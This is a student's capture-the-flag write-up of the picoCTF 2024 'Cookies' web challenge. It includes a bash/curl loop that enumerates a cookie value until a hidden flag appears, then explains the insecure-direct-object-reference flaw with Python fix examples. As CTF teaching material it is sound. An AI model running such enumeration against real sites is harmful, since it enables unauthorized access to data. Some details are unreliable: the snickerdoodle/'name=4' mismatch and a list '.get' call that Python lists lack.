# Cookies — picoCTF 2024

| Field | Value |
|---|---|
| Platform | picoCTF (annual challenge) |
| Difficulty | Easy |
| Category | Web / Cookies |
| Date solved | 2024-09-29 |
| Time spent | ~15m |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

The day after GET aHEAD. Continued the picoCTF web track on Sunday. From the challenge title and category, this was clearly going to be about cookie manipulation.

## Recon

The challenge page is a simple form: a dropdown labeled "What kind of cookie do you like?" with a list of 18 cookie types (chocolate chip, oatmeal raisin, snickerdoodle, gingersnap, etc.). Submit a choice — get a response like:

```
I love snickerdoodle cookies! Especially with cookies!
```

DevTools → Application → Cookies on the response page:

```
name=4
```

Selecting different dropdown items changes the `name` cookie value to a different integer (chocolate chip → 0, oatmeal raisin → 1, snickerdoodle → 2, ...). The dropdown only goes up to 17 (eighteen options). But the cookie is just an unconstrained integer — the server reads `name=N` and looks up the Nth value in some array.

Hypothesis: the array has more entries than the dropdown exposes. One of them is the flag.

## Walk-through

Iterate the cookie value:

```bash
for n in {0..30}; do
  body=$(curl -s -b "name=$n" http://<host>:<port>/check)
  echo "n=$n -> $body" | head -c 200
  echo
done
```

Output:

```
n=0  -> I love chocolate chip cookies! Especially with cookies!
n=1  -> I love oatmeal raisin cookies! Especially with cookies!
...
n=17 -> I love butter cookies! Especially with cookies!
n=18 -> Flag: picoCTF{3v3ry1_l0v3s_c00k135_88a8b2cb}
n=19 -> I love chocolate chip cookies! ...    (wrap-around or default)
```

Flag at index 18 — one past the end of the dropdown. Done.

## What I learned

A short, narrow lesson that I keep coming back to in my own little Flask experiments:

**Server-side checks should never trust integer-keyed lookups without bounds.** The vulnerability shape is `array[user_supplied_index]` where `user_supplied_index` isn't validated against the array's actual length. In Python, depending on how the lookup is done, you get one of several behaviours:

```python
arr = ["choco", "oatmeal", ...]   # length 18

# Bad: trusts user input
arr[int(request.cookies.get("name"))]
# arr[18] -> IndexError if no try/except, but in some web frameworks
# this returns a generic error or a Python KeyError that leaks structure

# Less bad but still iffy:
arr.get(int(request.cookies.get("name")), "default")
# returns "default" for out-of-range — no leak but possibly business-logic bypass

# Good:
idx = int(request.cookies.get("name"))
if 0 <= idx < len(arr):
    return arr[idx]
else:
    abort(400)
```

For this challenge specifically the developer (deliberately) appended a flag to a separate array, beyond the dropdown's exposed range, and trusted that nobody would send `name=18` directly. CTFs love this pattern because it's a clean teaching example — but variants of "trust the dropdown to constrain user input" appear in real bugs all the time. I've seen it in real OSS web apps where a dropdown of US states is constrained client-side but the server accepts arbitrary integer state IDs and reads from a 51-entry array (the 51st being a debug/test entry nobody cleaned up before deployment).

For SOC / blue-team detection: this is the kind of thing you can't really catch from the network layer — it's a logic bug entirely inside the application. Code review and fuzzing-against-cookie-values are the right tools. Burp's Intruder configured to iterate a cookie value through a numeric range (with response-content diff detection) is the canonical way to find these in the wild.

## Things I tried that didn't work

- **Tried the obvious dropdown values first (0-17)** — got the expected non-flag responses. The conceptual leap was "what if the dropdown is just a UI constraint, not a server one?" — that took maybe 30 seconds of staring at the cookie value before clicking.
- **Almost stopped at n=20 in my loop** — the flag was at 18, very early. Had I started the loop at 20 (assuming the flag would be far past the visible range), I would have wrapped around and missed it. Lesson: always start enumerations from 0 with reasonable bounds.

## Reference

- Burp Suite Intruder is the right tool for "iterate this cookie value, watch responses": Sniper attack, payload type Numbers, range 0–N.
- OWASP IDOR (Insecure Direct Object Reference) is the canonical name for this vulnerability category. Cookies are one delivery vector; URL parameters and JSON body fields are the others.

15 minutes, clean lesson. picoCTF web track works exactly the way it should — one challenge, one specific concept, retainable.
